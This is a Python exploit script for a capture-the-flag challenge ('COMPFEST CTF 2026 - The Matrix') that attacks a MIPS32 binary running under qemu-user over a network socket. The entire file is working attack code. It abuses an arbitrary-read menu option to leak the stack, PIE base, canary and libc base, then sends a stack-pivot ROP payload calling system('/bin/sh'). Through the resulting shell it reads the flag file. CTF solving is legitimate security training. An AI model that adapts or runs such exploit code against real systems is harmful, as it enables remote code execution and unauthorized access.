#!/usr/bin/env python3
"""COMPFEST CTF 2026 - The Matrix

Dependency-free exploit for the team instance.  The target is a MIPS32
big-endian program running under qemu-user.
"""

import os
import re
import socket
import struct
import sys
import time


HOST = os.environ.get("HOST", "REMOTE_HOST")
PORT = int(os.environ.get("PORT", "5000"))


class Tube:
    def __init__(self, host: str, port: int):
        self.s = socket.create_connection((host, port), timeout=8)
        self.buf = b""

    def send(self, data: bytes) -> None:
        self.s.sendall(data)

    def sendline(self, data: bytes) -> None:
        self.send(data + b"\n")

    def recvuntil(self, marker: bytes) -> bytes:
        while marker not in self.buf:
            chunk = self.s.recv(4096)
            if not chunk:
                raise EOFError(f"connection closed before {marker!r}")
            self.buf += chunk
        end = self.buf.index(marker) + len(marker)
        result, self.buf = self.buf[:end], self.buf[end:]
        return result

    def recvrepeat(self, timeout: float = 3.0) -> bytes:
        result, self.buf = self.buf, b""
        self.s.settimeout(timeout)
        try:
            while True:
                chunk = self.s.recv(4096)
                if not chunk:
                    break
                result += chunk
                # Once data starts arriving, only wait briefly for more.
                self.s.settimeout(0.3)
        except TimeoutError:
            pass
        return result


def p32be(value: int) -> bytes:
    return struct.pack(">I", value & 0xFFFFFFFF)


def main() -> None:
    io = Tube(HOST, PORT)
    banner = io.recvuntil(b"> ")
    match = re.search(rb"residual self image: 0x([0-9a-fA-F]+)", banner)
    if not match:
        raise RuntimeError("could not parse stack leak")
    leak = int(match.group(1), 16)

    def scan(address: int) -> int:
        """Use menu option 1 as a 4-byte aligned arbitrary read."""
        io.sendline(b"1")
        io.recvuntil(b"address? ")
        io.sendline(hex(address).encode())
        reply = io.recvuntil(b"> ")
        word = re.match(rb"([0-9a-fA-F]{8})", reply)
        if not word:
            raise RuntimeError(f"scan failed at {address:#x}: {reply!r}")
        return int(word.group(1), 16)

    # L is the first byte written by option 2.  Recover the PIE base from
    # main's saved $gp, preserve the stack canary, and recover libc from a
    # saved libc return address farther up the stack.
    main_base = scan(leak - 0x2C) - 0x28010
    canary = scan(leak + 0x30)
    libc_base = scan(leak - 0x128) - 0x889C0

    pivot = main_base + 0xD1C
    system = libc_base + 0x4EAC8
    call_gadget = libc_base + 0x30DAC

    print(f"[+] write buffer: {leak:#010x}")
    print(f"[+] main base:    {main_base:#010x}")
    print(f"[+] libc base:    {libc_base:#010x}")
    print(f"[+] canary:       {canary:#010x}")

    # Refuse to continue if the remote image is not the one analyzed.  These
    # are the five MIPS instructions used to load a0/t9 and call system.
    expected = [0x8FA40018, 0x10A40005, 0x8FB90024, 0x0320F809, 0]
    actual = [scan(call_gadget + 4 * i) for i in range(len(expected))]
    if actual != expected:
        raise RuntimeError("unexpected libc; call gadget signature differs")

    payload = bytearray(b"A" * 0x3C)
    payload[0x00:0x04] = p32be(0)             # second epilogue: restored fp
    payload[0x04:0x08] = p32be(call_gadget)   # second epilogue: restored ra
    payload[0x10:0x18] = b"/bin/sh\x00"
    payload[0x20:0x24] = p32be(leak + 0x10)   # [new sp+0x18] -> a0
    payload[0x2C:0x30] = p32be(system)        # [new sp+0x24] -> t9
    payload[0x30:0x34] = p32be(canary)
    payload[0x34:0x38] = p32be(leak - 0x70)   # saved fp: pivot base
    payload[0x38:0x3C] = p32be(pivot)         # saved ra: run epilogue again

    io.sendline(b"2")
    io.recvuntil(b"data? ")
    io.send(bytes(payload))

    # system("/bin/sh") gives a non-interactive, promptless shell.  As the
    # challenge hint suggests, send an explicit command instead of waiting for
    # a prompt.
    time.sleep(0.4)
    io.sendline(b"ls; cat /flag/flag.txt; echo __END__")
    output = io.recvrepeat(5.0)
    sys.stdout.buffer.write(output)
    sys.stdout.buffer.flush()

    flag = re.search(rb"COMPFEST18\{[^\r\n}]+\}", output)
    if not flag:
        raise RuntimeError("shell opened, but no flag was found in its output")
    print(f"[+] flag: {flag.group().decode()}")


if __name__ == "__main__":
    main()
